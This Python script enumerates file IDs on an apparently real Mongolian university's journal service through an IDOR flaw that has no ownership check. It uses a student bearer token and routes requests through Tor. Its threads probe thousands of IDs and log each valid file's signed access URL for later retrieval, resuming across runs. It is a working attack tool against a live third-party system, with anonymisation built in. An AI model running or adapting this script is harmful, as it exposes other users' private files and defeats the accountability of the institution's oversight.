#!/usr/bin/env python3
"""
notefile_extent2.py — re-scan the NoteFileAccess fileID space ABOVE 3113.

Prior sessions concluded the IDOR extent was "3..3113, nothing beyond".  A live
re-test on 2026-09-15 returned 200 for fileID=3114 → the space has grown (new
2026 autumn-term uploads) or the earlier "final" claim was wrong.

This scans a range through the phost NoteFileAccess oracle (Bearer = any user,
no course-ownership check) and records every valid fileID + its signed
AccessFile URL.  Read-only.  Resumable via notefile_extent_state.json.

Usage:
    python3 notefile_extent2.py [LO] [HI] [WORKERS]
    python3 notefile_extent2.py 3114 20000 10
"""
import json
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
HITS = ROOT / "notefile_extent_hits.jsonl"
STATE = ROOT / "notefile_extent_state.json"


def main():
    lo = int(sys.argv[1]) if len(sys.argv) > 1 else 3114
    hi = int(sys.argv[2]) if len(sys.argv) > 2 else 20000
    workers = int(sys.argv[3]) if len(sys.argv) > 3 else 10

    ghost.activate("tor")
    stud = json.load(open(ROOT / "auth_data.json"))
    tok = stud["access_token"]
    state = json.loads(STATE.read_text()) if STATE.exists() else {}
    lock = threading.Lock()
    done = [0]
    valid = [0]
    t0 = time.time()
    H = {"Authorization": f"Bearer {tok}"}

    def worker(wid):
        sess = ghost.session()
        for fid in range(lo + wid, hi + 1, workers):
            if str(fid) in state:
                continue
            try:
                r = sess.get("https://phost.num.edu.mn/journal/NoteFileAccess",
                             params={"fileID": fid}, headers=H, timeout=12)
                if r.status_code == 200:
                    url = r.text.strip().strip('"')
                    cls = "valid"
                    with lock:
                        valid[0] += 1
                        with open(HITS, "a") as f:
                            f.write(json.dumps({"ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                                                "fileID": fid, "access_url": url},
                                               ensure_ascii=False) + "\n")
                        if valid[0] % 25 == 0:
                            print(f"🎯 {valid[0]} valid @ fileID={fid}", flush=True)
                elif r.status_code == 400:
                    cls = "invalid"
                else:
                    cls = f"st{r.status_code}"
            except Exception as e:
                cls = f"err:{type(e).__name__}"
            with lock:
                state[str(fid)] = cls
                done[0] += 1
                if done[0] % 500 == 0:
                    el = time.time() - t0
                    STATE.write_text(json.dumps(state))
                    print(f"[{time.strftime('%H:%M:%S')}] {done[0]} probed "
                          f"({done[0]/el:.1f}/s) valid={valid[0]}", flush=True)

    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(worker, range(workers)))
    STATE.write_text(json.dumps(state))
    print(f"DONE {lo}..{hi}: {done[0]} probed, {valid[0]} valid", flush=True)


if __name__ == "__main__":
    main()
